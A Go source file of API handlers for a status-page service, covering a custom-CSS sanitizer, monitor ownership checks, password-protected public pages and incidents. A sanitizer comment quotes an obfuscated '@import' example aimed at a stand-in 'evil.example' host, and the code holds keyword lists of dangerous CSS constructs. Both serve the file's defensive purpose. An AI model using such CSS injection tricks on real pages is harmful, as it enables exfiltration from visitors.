package api

import (
	"crypto/subtle"
	"encoding/json"
	"fmt"
	"net/http"
	"strconv"
	"strings"
	"time"

	"github.com/go-chi/chi/v5"
	cssscanner "github.com/gorilla/css/scanner"
	"golang.org/x/crypto/bcrypt"
	"gorm.io/gorm"

	"github.com/fuomag9/uptime-kabomba/internal/models"
)

// allowedAtRules are the only at-rules custom status-page CSS may use.
// Everything else - known-dangerous (@import, @namespace) or simply unknown
// - is stripped. Defaulting to deny (rather than blocking a rule blocklist)
// matters here: an at-keyword the scanner doesn't recognize as one of these
// is dropped rather than passed through, which is what closes comment-split
// obfuscation like "@im/**/port \"https://evil.example/x.css\";" - "@im" is
// not an allowed at-rule, so everything up to the next ";"/"{" (including
// the reassembled "port" and the string) is discarded with it, rather than
// individually surviving as "harmless" tokens that reassemble into a working
// @import once the comment between them is removed.
var allowedAtRules = map[string]bool{
	"@media":             true,
	"@supports":          true,
	"@font-face":         true,
	"@keyframes":         true,
	"@-webkit-keyframes": true,
	"@-moz-keyframes":    true,
	"@page":              true,
	"@container":         true,
	"@layer":             true,
	"@property":          true,
	"@scope":             true,
	"@starting-style":    true,
}

// sanitizeCustomCSS tokenizes the provided CSS (rather than pattern-matching
// on the raw string) and drops constructs that can turn a public status
// page's custom CSS into an exfiltration or tracking vector. Comments and
// backslash-containing tokens are replaced with a single space (never empty
// string) so adjacent tokens cannot glue back into "@import" or "url(".
// Passes repeat up to 3 times to reach a fixed point.
func sanitizeCustomCSS(css string) string {
	if css == "" {
		return ""
	}
	result := css
	for i := 0; i < 3; i++ {
		next := sanitizeCustomCSSPass(result)
		if next == result {
			break
		}
		result = next
	}
	return result
}

func sanitizeCustomCSSPass(css string) string {
	s := cssscanner.New(css)
	var out strings.Builder
	skipStatement := false

	for {
		tok := s.Next()
		if tok.Type == cssscanner.TokenEOF || tok.Type == cssscanner.TokenError {
			break
		}

		if strings.Contains(tok.Value, `\`) {
			out.WriteByte(' ')
			continue
		}

		if skipStatement {
			if tok.Type == cssscanner.TokenChar && (tok.Value == ";" || tok.Value == "{") {
				skipStatement = false
			}
			continue
		}

		lower := strings.ToLower(tok.Value)

		switch tok.Type {
		case cssscanner.TokenComment, cssscanner.TokenCDO, cssscanner.TokenCDC:
			out.WriteByte(' ')
			continue
		case cssscanner.TokenAtKeyword:
			if !allowedAtRules[lower] {
				skipStatement = true
				out.WriteByte(' ')
				continue
			}
		case cssscanner.TokenURI:
			// The whole url(...) - including its contents - is a single
			// token here; drop it entirely.
			out.WriteByte(' ')
			continue
		case cssscanner.TokenFunction:
			name := strings.TrimSuffix(lower, "(")
			if name == "url" || name == "url-prefix" || name == "domain" || name == "expression" ||
				name == "image-set" || name == "-webkit-image-set" || name == "cross-fade" || name == "src" {
				depth := 1
				for depth > 0 {
					t := s.Next()
					if t.Type == cssscanner.TokenEOF || t.Type == cssscanner.TokenError {
						break
					}
					if t.Type == cssscanner.TokenFunction || (t.Type == cssscanner.TokenChar && t.Value == "(") {
						depth++
					} else if t.Type == cssscanner.TokenChar && t.Value == ")" {
						depth--
					}
				}
				out.WriteByte(' ')
				continue
			}
		case cssscanner.TokenIdent, cssscanner.TokenString:
			if strings.Contains(lower, "javascript:") || strings.Contains(lower, "expression") ||
				strings.Contains(lower, "-moz-binding") || strings.Contains(lower, "behavior") {
				out.WriteByte(' ')
				continue
			}
		}

		out.WriteString(tok.Value)
	}

	result := out.String()
	// Defense in depth against anything the tokenizer pass above missed.
	result = strings.ReplaceAll(result, "<", "")
	result = strings.ReplaceAll(result, ">", "")
	return result
}

func deduplicateIntIDs(ids []int) []int {
	if len(ids) == 0 {
		return nil
	}
	seen := make(map[int]struct{}, len(ids))
	out := make([]int, 0, len(ids))
	for _, id := range ids {
		if _, ok := seen[id]; !ok {
			seen[id] = struct{}{}
			out = append(out, id)
		}
	}
	return out
}

// verifyMonitorOwnership returns an error unless every ID in monitorIDs
// belongs to userID. Status pages are the only unauthenticated read surface
// in the app, so letting a caller attach a monitor they don't own would turn
// one authenticated account into a permanent, unauthenticated, cross-tenant
// oracle for that monitor's data via the public status page endpoints.
func verifyMonitorOwnership(db *gorm.DB, monitorIDs []int, userID int) error {
	if len(monitorIDs) == 0 {
		return nil
	}

	unique := make(map[int]struct{}, len(monitorIDs))
	for _, id := range monitorIDs {
		unique[id] = struct{}{}
	}
	ids := make([]int, 0, len(unique))
	for id := range unique {
		ids = append(ids, id)
	}

	var ownedCount int64
	if err := db.Model(&models.Monitor{}).
		Where("id IN ? AND user_id = ?", ids, userID).
		Count(&ownedCount).Error; err != nil {
		return fmt.Errorf("failed to verify monitor ownership")
	}
	if int(ownedCount) != len(ids) {
		return fmt.Errorf("one or more monitors not found")
	}
	return nil
}

func hasValidStatusPagePassword(r *http.Request, page *models.StatusPage) bool {
	if page.Password == "" {
		return true
	}
	provided := r.Header.Get("X-Status-Page-Password")
	if provided == "" {
		return false
	}
	if strings.HasPrefix(page.Password, "$2") {
		return bcrypt.CompareHashAndPassword([]byte(page.Password), []byte(provided)) == nil
	}
	return subtle.ConstantTimeCompare([]byte(page.Password), []byte(provided)) == 1
}

// HandleGetStatusPages returns all status pages for the current user
func HandleGetStatusPages(db *gorm.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		user := r.Context().Value(userContextKey).(*models.User)

		var pages []models.StatusPage
		err := db.Where("user_id = ?", user.ID).
			Order("created_at DESC").
			Find(&pages).Error

		if err != nil {
			http.Error(w, "Failed to fetch status pages", http.StatusInternalServerError)
			return
		}

		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(pages)
	}
}

// HandleGetStatusPage returns a single status page by ID
func HandleGetStatusPage(db *gorm.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		user := r.Context().Value(userContextKey).(*models.User)
		pageID, err := strconv.Atoi(chi.URLParam(r, "id"))
		if err != nil {
			http.Error(w, "Invalid status page ID", http.StatusBadRequest)
			return
		}

		var page models.StatusPage
		err = db.Where("id = ? AND user_id = ?", pageID, user.ID).
			First(&page).Error

		if err != nil {
			if err == gorm.ErrRecordNotFound {
				http.Error(w, "Status page not found", http.StatusNotFound)
			} else {
				http.Error(w, "Failed to fetch status page", http.StatusInternalServerError)
			}
			return
		}

		// Get monitors for this status page
		var monitors []models.Monitor
		db.Joins("INNER JOIN status_page_monitors spm ON monitors.id = spm.monitor_id").
			Where("spm.status_page_id = ?", pageID).
			Order("monitors.name ASC").
			Find(&monitors)

		result := models.StatusPageWithMonitors{
			StatusPage: page,
			Monitors:   monitors,
		}

		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(result)
	}
}

// HandleCreateStatusPage creates a new status page
func HandleCreateStatusPage(db *gorm.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		user := r.Context().Value(userContextKey).(*models.User)

		var req struct {
			Slug          string `json:"slug"`
			Title         string `json:"title"`
			Description   string `json:"description"`
			Published     bool   `json:"published"`
			ShowPoweredBy bool   `json:"show_powered_by"`
			Theme         string `json:"theme"`
			CustomCSS     string `json:"custom_css"`
			Password      string `json:"password"`
			MonitorIDs    []int  `json:"monitor_ids"`
		}

		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			http.Error(w, "Invalid request body", http.StatusBadRequest)
			return
		}

		req.Slug = strings.TrimSpace(req.Slug)
		req.Title = strings.TrimSpace(req.Title)
		if req.Slug == "" || req.Title == "" {
			http.Error(w, "Slug and title are required", http.StatusBadRequest)
			return
		}

		// Validate slug is unique
		var count int64
		if err := db.Model(&models.StatusPage{}).
			Where("slug = ?", req.Slug).
			Count(&count).Error; err != nil {
			http.Error(w, "Failed to validate slug", http.StatusInternalServerError)
			return
		}
		if count > 0 {
			http.Error(w, "Slug already exists", http.StatusConflict)
			return
		}

		monitorIDs := deduplicateIntIDs(req.MonitorIDs)

		// Every monitor_id must belong to the caller - otherwise an
		// authenticated user could attach (and later, via the unauthenticated
		// public read endpoints, leak) another tenant's monitor data by
		// guessing/enumerating monitor IDs.
		if err := verifyMonitorOwnership(db, monitorIDs, user.ID); err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}

		// Create status page
		now := time.Now()
		page := models.StatusPage{
			UserID:        user.ID,
			Slug:          req.Slug,
			Title:         req.Title,
			Description:   req.Description,
			Published:     req.Published,
			ShowPoweredBy: req.ShowPoweredBy,
			Theme:         req.Theme,
			CustomCSS:     sanitizeCustomCSS(req.CustomCSS),
			CreatedAt:     now,
			UpdatedAt:     now,
		}

		if req.Password != "" {
			hashed, err := bcrypt.GenerateFromPassword([]byte(req.Password), bcrypt.DefaultCost)
			if err != nil {
				http.Error(w, "Failed to set password", http.StatusInternalServerError)
				return
			}
			page.Password = string(hashed)
		}

		err := db.Transaction(func(tx *gorm.DB) error {
			// Create status page
			if err := tx.Create(&page).Error; err != nil {
				return err
			}

			// Add deduplicated monitors to status page (fail transaction on error)
			for _, monitorID := range monitorIDs {
				spm := models.StatusPageMonitor{
					StatusPageID: page.ID,
					MonitorID:    monitorID,
				}
				if err := tx.Create(&spm).Error; err != nil {
					return err
				}
			}

			return nil
		})

		if err != nil {
			http.Error(w, "Failed to create status page", http.StatusInternalServerError)
			return
		}

		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusCreated)
		json.NewEncoder(w).Encode(page)
	}
}

// HandleUpdateStatusPage updates an existing status page
func HandleUpdateStatusPage(db *gorm.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		user := r.Context().Value(userContextKey).(*models.User)
		pageID, err := strconv.Atoi(chi.URLParam(r, "id"))
		if err != nil {
			http.Error(w, "Invalid status page ID", http.StatusBadRequest)
			return
		}

		var req struct {
			Slug          string `json:"slug"`
			Title         string `json:"title"`
			Description   string `json:"description"`
			Published     bool   `json:"published"`
			ShowPoweredBy bool   `json:"show_powered_by"`
			Theme         string `json:"theme"`
			CustomCSS     string `json:"custom_css"`
			Password      string `json:"password"`
			MonitorIDs    []int  `json:"monitor_ids"`
		}

		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			http.Error(w, "Invalid request body", http.StatusBadRequest)
			return
		}

		req.Slug = strings.TrimSpace(req.Slug)
		req.Title = strings.TrimSpace(req.Title)
		if req.Slug == "" || req.Title == "" {
			http.Error(w, "Slug and title are required", http.StatusBadRequest)
			return
		}

		// Verify ownership
		var count int64
		if err := db.Model(&models.StatusPage{}).
			Where("id = ? AND user_id = ?", pageID, user.ID).
			Count(&count).Error; err != nil {
			http.Error(w, "Failed to verify status page", http.StatusInternalServerError)
			return
		}
		if count == 0 {
			http.Error(w, "Status page not found", http.StatusNotFound)
			return
		}

		// Check slug uniqueness (excluding current page)
		if err := db.Model(&models.StatusPage{}).
			Where("slug = ? AND id != ?", req.Slug, pageID).
			Count(&count).Error; err != nil {
			http.Error(w, "Failed to validate slug", http.StatusInternalServerError)
			return
		}
		if count > 0 {
			http.Error(w, "Slug already exists", http.StatusConflict)
			return
		}

		monitorIDs := deduplicateIntIDs(req.MonitorIDs)

		// Every monitor_id must belong to the caller (see HandleCreateStatusPage).
		if err := verifyMonitorOwnership(db, monitorIDs, user.ID); err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}

		// Update status page using transaction
		err = db.Transaction(func(tx *gorm.DB) error {
			updates := map[string]interface{}{
				"slug":            req.Slug,
				"title":           req.Title,
				"description":     req.Description,
				"published":       req.Published,
				"show_powered_by": req.ShowPoweredBy,
				"theme":           req.Theme,
				"custom_css":      sanitizeCustomCSS(req.CustomCSS),
				"updated_at":      time.Now(),
			}

			if req.Password != "" {
				hashed, err := bcrypt.GenerateFromPassword([]byte(req.Password), bcrypt.DefaultCost)
				if err != nil {
					return err
				}
				updates["password"] = string(hashed)
			}

			err := tx.Model(&models.StatusPage{}).
				Where("id = ? AND user_id = ?", pageID, user.ID).
				Updates(updates).Error
			if err != nil {
				return err
			}

			// Delete all existing monitor associations
			if err := tx.Where("status_page_id = ?", pageID).
				Delete(&models.StatusPageMonitor{}).Error; err != nil {
				return err
			}

			// Add new deduplicated monitors
			for _, monitorID := range monitorIDs {
				spm := models.StatusPageMonitor{
					StatusPageID: pageID,
					MonitorID:    monitorID,
				}
				if err := tx.Create(&spm).Error; err != nil {
					return err
				}
			}

			return nil
		})

		if err != nil {
			http.Error(w, "Failed to update status page", http.StatusInternalServerError)
			return
		}

		// Return updated page
		var page models.StatusPage
		db.Where("id = ?", pageID).First(&page)

		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(page)
	}
}

// HandleDeleteStatusPage deletes a status page
func HandleDeleteStatusPage(db *gorm.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		user := r.Context().Value(userContextKey).(*models.User)
		pageID, err := strconv.Atoi(chi.URLParam(r, "id"))
		if err != nil {
			http.Error(w, "Invalid status page ID", http.StatusBadRequest)
			return
		}

		// Delete from database
		result := db.Where("id = ? AND user_id = ?", pageID, user.ID).
			Delete(&models.StatusPage{})

		if result.Error != nil {
			http.Error(w, "Failed to delete status page", http.StatusInternalServerError)
			return
		}

		if result.RowsAffected == 0 {
			http.Error(w, "Status page not found", http.StatusNotFound)
			return
		}

		w.WriteHeader(http.StatusNoContent)
	}
}

// HandleGetPublicStatusPage returns a public status page by slug (no auth required)
func HandleGetPublicStatusPage(db *gorm.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		slug := chi.URLParam(r, "slug")

		var page models.StatusPage
		err := db.Where("slug = ? AND published = ?", slug, true).
			First(&page).Error

		if err != nil {
			if err == gorm.ErrRecordNotFound {
				http.Error(w, "Status page not found", http.StatusNotFound)
			} else {
				http.Error(w, "Failed to fetch status page", http.StatusInternalServerError)
			}
			return
		}

		if !hasValidStatusPagePassword(r, &page) {
			http.Error(w, "Status page password required", http.StatusUnauthorized)
			return
		}

		// Re-sanitize on every read (not just at write time) so any row
		// written before this sanitizer existed is cleaned up retroactively.
		page.CustomCSS = sanitizeCustomCSS(page.CustomCSS)

		// Get monitors with their latest heartbeat using a safe public DTO so
		// internal URLs, auth headers, credentials, docker_host, and config
		// secrets are never exposed on unauthenticated public status pages.
		type StatusHistoryBucket struct {
			Start  time.Time `json:"start"`
			Status int       `json:"status"`
		}
		type PublicStatusMonitor struct {
			ID            int                   `json:"id"`
			Name          string                `json:"name"`
			Type          string                `json:"type"`
			Interval      int                   `json:"interval"`
			Active        bool                  `json:"active"`
			LastHeartbeat *models.Heartbeat     `json:"last_heartbeat"`
			History       []StatusHistoryBucket `json:"history"`
		}

		// Scope by the page owner as well as the association, so a monitor
		// that was linked before ownership was enforced at write time (or
		// whose owner changed since) can never leak through a page it no
		// longer belongs to.
		var monitors []models.Monitor
		db.Joins("INNER JOIN status_page_monitors spm ON monitors.id = spm.monitor_id").
			Where("spm.status_page_id = ? AND monitors.user_id = ?", page.ID, page.UserID).
			Order("monitors.name ASC").
			Find(&monitors)

		monitorsWithStatus := make([]PublicStatusMonitor, len(monitors))
		monitorIDs := make([]int, 0, len(monitors))
		for i, monitor := range monitors {
			monitorsWithStatus[i] = PublicStatusMonitor{
				ID:       monitor.ID,
				Name:     monitor.Name,
				Type:     monitor.Type,
				Interval: monitor.Interval,
				Active:   monitor.Active,
			}
			monitorIDs = append(monitorIDs, monitor.ID)
		}

		// Get latest heartbeat per monitor using a single batched DISTINCT ON query
		lastHeartbeatStatusByMonitor := make(map[int]int, len(monitorIDs))
		if len(monitorIDs) > 0 {
			var latestRows []models.Heartbeat
			if err := db.Raw(`
				SELECT DISTINCT ON (monitor_id) *
				FROM heartbeats
				WHERE monitor_id IN ?
				ORDER BY monitor_id, time DESC, id DESC
			`, monitorIDs).Scan(&latestRows).Error; err == nil {
				latestByMonitor := make(map[int]models.Heartbeat, len(latestRows))
				for _, hb := range latestRows {
					latestByMonitor[hb.MonitorID] = hb
					lastHeartbeatStatusByMonitor[hb.MonitorID] = hb.Status
				}
				for i, monitor := range monitors {
					if hb, ok := latestByMonitor[monitor.ID]; ok {
						monitorsWithStatus[i].LastHeartbeat = &hb
					}
				}
			}
		}

		// Build last-1h status history per monitor (bucket size = max(60s, monitor interval))
		now := time.Now().UTC()
		start := now.Add(-1 * time.Hour)
		historyByMonitor := make(map[int][]StatusHistoryBucket, len(monitors))
		intervalByMonitor := make(map[int]time.Duration, len(monitors))

		monitorIntervalByID := make(map[int]int, len(monitors))
		for _, monitor := range monitors {
			monitorIntervalByID[monitor.ID] = monitor.Interval
		}

		for _, monitorID := range monitorIDs {
			intervalSeconds := 60
			if interval, ok := monitorIntervalByID[monitorID]; ok && interval > 0 {
				if interval > intervalSeconds {
					intervalSeconds = interval
				}
			}

			interval := time.Duration(intervalSeconds) * time.Second
			intervalByMonitor[monitorID] = interval

			bucketCount := int((1*time.Hour + interval - 1) / interval)
			buckets := make([]StatusHistoryBucket, bucketCount)
			for i := 0; i < bucketCount; i++ {
				buckets[i] = StatusHistoryBucket{
					Start:  start.Add(time.Duration(i) * interval),
					Status: -1,
				}
			}
			historyByMonitor[monitorID] = buckets
		}

		if len(monitorIDs) > 0 {
			type bucketRow struct {
				MonitorID int   `gorm:"column:monitor_id"`
				Bucket    int64 `gorm:"column:bucket"`
				MaxWeight int   `gorm:"column:max_weight"`
			}

			var rows []bucketRow
			db.Raw(`
				SELECT
					h.monitor_id,
					FLOOR(EXTRACT(EPOCH FROM h.time) / GREATEST(60, m.interval)) AS bucket,
					MAX(
						CASE h.status
							WHEN 0 THEN 4
							WHEN 3 THEN 3
							WHEN 2 THEN 2
							WHEN 1 THEN 1
							ELSE 0
						END
					) AS max_weight
				FROM heartbeats h
				JOIN monitors m ON m.id = h.monitor_id
				WHERE h.monitor_id IN ? AND h.time >= ?
				GROUP BY h.monitor_id, bucket, GREATEST(60, m.interval)
				ORDER BY h.monitor_id, bucket ASC
			`, monitorIDs, start).Scan(&rows)

			type lastStatusRow struct {
				MonitorID int `gorm:"column:monitor_id"`
				Status    int `gorm:"column:status"`
			}
			var priorRows []lastStatusRow
			lastStatusByMonitor := make(map[int]int, len(monitorIDs))
			if err := db.Raw(`
				SELECT DISTINCT ON (monitor_id) monitor_id, status
				FROM heartbeats
				WHERE monitor_id IN ? AND time < ?
				ORDER BY monitor_id, time DESC, id DESC
			`, monitorIDs, start).Scan(&priorRows).Error; err == nil {
				for _, row := range priorRows {
					lastStatusByMonitor[row.MonitorID] = row.Status
				}
			}

			bucketStatusByMonitor := make(map[int]map[int]int, len(monitorIDs))
			for _, row := range rows {
				buckets, ok := historyByMonitor[row.MonitorID]
				if !ok || len(buckets) == 0 {
					continue
				}

				interval := intervalByMonitor[row.MonitorID]
				if interval <= 0 {
					interval = time.Minute
				}
				intervalSeconds := int64(interval.Seconds())
				if intervalSeconds <= 0 {
					continue
				}

				bucketStartIndex := start.Unix() / intervalSeconds
				idx := int(row.Bucket - bucketStartIndex)
				if idx < 0 || idx >= len(buckets) {
					continue
				}

				status := -1
				switch row.MaxWeight {
				case 4:
					status = 0
				case 3:
					status = 3
				case 2:
					status = 2
				case 1:
					status = 1
				}
				if _, ok := bucketStatusByMonitor[row.MonitorID]; !ok {
					bucketStatusByMonitor[row.MonitorID] = make(map[int]int)
				}
				bucketStatusByMonitor[row.MonitorID][idx] = status
			}

			for _, monitorID := range monitorIDs {
				buckets, ok := historyByMonitor[monitorID]
				if !ok || len(buckets) == 0 {
					continue
				}

				lastStatus, hasLast := lastStatusByMonitor[monitorID]
				if !hasLast {
					if hbStatus, ok := lastHeartbeatStatusByMonitor[monitorID]; ok {
						lastStatus = hbStatus
						hasLast = true
					}
				}
				for i := range buckets {
					if statusMap, ok := bucketStatusByMonitor[monitorID]; ok {
						if status, ok := statusMap[i]; ok {
							buckets[i].Status = status
							lastStatus = status
							hasLast = true
							continue
						}
					}

					if hasLast {
						buckets[i].Status = lastStatus
					}
				}
			}
		}

		for i, monitor := range monitors {
			if history, ok := historyByMonitor[monitor.ID]; ok {
				monitorsWithStatus[i].History = history
			}
		}

		// Get recent incidents
		var incidents []models.Incident
		db.Where("status_page_id = ?", page.ID).
			Order("pin DESC, created_at DESC").
			Limit(10).
			Find(&incidents)

		result := map[string]interface{}{
			"page":      page,
			"monitors":  monitorsWithStatus,
			"incidents": incidents,
		}

		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(result)
	}
}

// HandleGetPublicStatusPageHeartbeats returns monitor heartbeats for a public status page
func HandleGetPublicStatusPageHeartbeats(db *gorm.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		slug := chi.URLParam(r, "slug")
		monitorID, err := strconv.Atoi(chi.URLParam(r, "id"))
		if err != nil {
			http.Error(w, "Invalid monitor ID", http.StatusBadRequest)
			return
		}

		// Ensure status page exists and is published
		var page models.StatusPage
		if err := db.Where("slug = ? AND published = ?", slug, true).
			First(&page).Error; err != nil {
			if err == gorm.ErrRecordNotFound {
				http.Error(w, "Status page not found", http.StatusNotFound)
			} else {
				http.Error(w, "Failed to fetch status page", http.StatusInternalServerError)
			}
			return
		}

		if !hasValidStatusPagePassword(r, &page) {
			http.Error(w, "Status page password required", http.StatusUnauthorized)
			return
		}

		// Ensure the monitor belongs to this page AND is still owned by the
		// page's owner (see HandleGetPublicStatusPage).
		var count int64
		if err := db.Table("status_page_monitors").
			Joins("INNER JOIN monitors ON monitors.id = status_page_monitors.monitor_id").
			Where("status_page_monitors.status_page_id = ? AND status_page_monitors.monitor_id = ? AND monitors.user_id = ?", page.ID, monitorID, page.UserID).
			Count(&count).Error; err != nil {
			http.Error(w, "Failed to verify monitor", http.StatusInternalServerError)
			return
		}
		if count == 0 {
			http.Error(w, "Monitor not found", http.StatusNotFound)
			return
		}

		// Get query params
		limitStr := r.URL.Query().Get("limit")
		period := r.URL.Query().Get("period")

		limit := 200
		if limitStr != "" {
			if l, err := strconv.Atoi(limitStr); err == nil && l > 0 && l <= 2000 {
				limit = l
			}
		}

		query := db.Where("monitor_id = ?", monitorID)
		if period == "" {
			period = "1h"
		}

		endTime := time.Now()
		switch period {
		case "1h":
			query = query.Where("time >= ? AND time <= ?", endTime.Add(-1*time.Hour), endTime)
		default:
			query = query.Where("time >= ? AND time <= ?", endTime.Add(-1*time.Hour), endTime)
		}

		var heartbeats []models.Heartbeat
		if err := query.Order("time DESC").
			Limit(limit).
			Find(&heartbeats).Error; err != nil {
			http.Error(w, "Failed to fetch heartbeats", http.StatusInternalServerError)
			return
		}

		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(heartbeats)
	}
}

// HandleGetIncidents returns all incidents for a status page
func HandleGetIncidents(db *gorm.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		user := r.Context().Value(userContextKey).(*models.User)
		pageID, err := strconv.Atoi(chi.URLParam(r, "id"))
		if err != nil {
			http.Error(w, "Invalid status page ID", http.StatusBadRequest)
			return
		}

		// Verify ownership
		var count int64
		if err := db.Model(&models.StatusPage{}).
			Where("id = ? AND user_id = ?", pageID, user.ID).
			Count(&count).Error; err != nil {
			http.Error(w, "Failed to verify status page", http.StatusInternalServerError)
			return
		}
		if count == 0 {
			http.Error(w, "Status page not found", http.StatusNotFound)
			return
		}

		var incidents []models.Incident
		err = db.Where("status_page_id = ?", pageID).
			Order("pin DESC, created_at DESC").
			Find(&incidents).Error

		if err != nil {
			http.Error(w, "Failed to fetch incidents", http.StatusInternalServerError)
			return
		}

		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(incidents)
	}
}

// HandleCreateIncident creates a new incident
func HandleCreateIncident(db *gorm.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		user := r.Context().Value(userContextKey).(*models.User)
		pageID, err := strconv.Atoi(chi.URLParam(r, "id"))
		if err != nil {
			http.Error(w, "Invalid status page ID", http.StatusBadRequest)
			return
		}

		// Verify ownership
		var count int64
		if err := db.Model(&models.StatusPage{}).
			Where("id = ? AND user_id = ?", pageID, user.ID).
			Count(&count).Error; err != nil {
			http.Error(w, "Failed to verify status page", http.StatusInternalServerError)
			return
		}
		if count == 0 {
			http.Error(w, "Status page not found", http.StatusNotFound)
			return
		}

		var req struct {
			Title   string `json:"title"`
			Content string `json:"content"`
			Style   string `json:"style"`
			Pin     bool   `json:"pin"`
		}

		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			http.Error(w, "Invalid request body", http.StatusBadRequest)
			return
		}

		now := time.Now()
		incident := models.Incident{
			StatusPageID: pageID,
			Title:        req.Title,
			Content:      req.Content,
			Style:        req.Style,
			Pin:          req.Pin,
			CreatedAt:    now,
			UpdatedAt:    now,
		}

		err = db.Create(&incident).Error
		if err != nil {
			http.Error(w, "Failed to create incident", http.StatusInternalServerError)
			return
		}

		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusCreated)
		json.NewEncoder(w).Encode(incident)
	}
}

// HandleDeleteIncident deletes an incident
func HandleDeleteIncident(db *gorm.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		user := r.Context().Value(userContextKey).(*models.User)
		pageID, err := strconv.Atoi(chi.URLParam(r, "id"))
		if err != nil {
			http.Error(w, "Invalid status page ID", http.StatusBadRequest)
			return
		}
		incidentID, err := strconv.Atoi(chi.URLParam(r, "incidentId"))
		if err != nil {
			http.Error(w, "Invalid incident ID", http.StatusBadRequest)
			return
		}

		// Verify ownership
		var count int64
		if err := db.Model(&models.StatusPage{}).
			Where("id = ? AND user_id = ?", pageID, user.ID).
			Count(&count).Error; err != nil {
			http.Error(w, "Failed to verify status page", http.StatusInternalServerError)
			return
		}
		if count == 0 {
			http.Error(w, "Status page not found", http.StatusNotFound)
			return
		}

		result := db.Where("id = ? AND status_page_id = ?", incidentID, pageID).
			Delete(&models.Incident{})

		if result.Error != nil {
			http.Error(w, "Failed to delete incident", http.StatusInternalServerError)
			return
		}

		if result.RowsAffected == 0 {
			http.Error(w, "Incident not found", http.StatusNotFound)
			return
		}

		w.WriteHeader(http.StatusNoContent)
	}
}
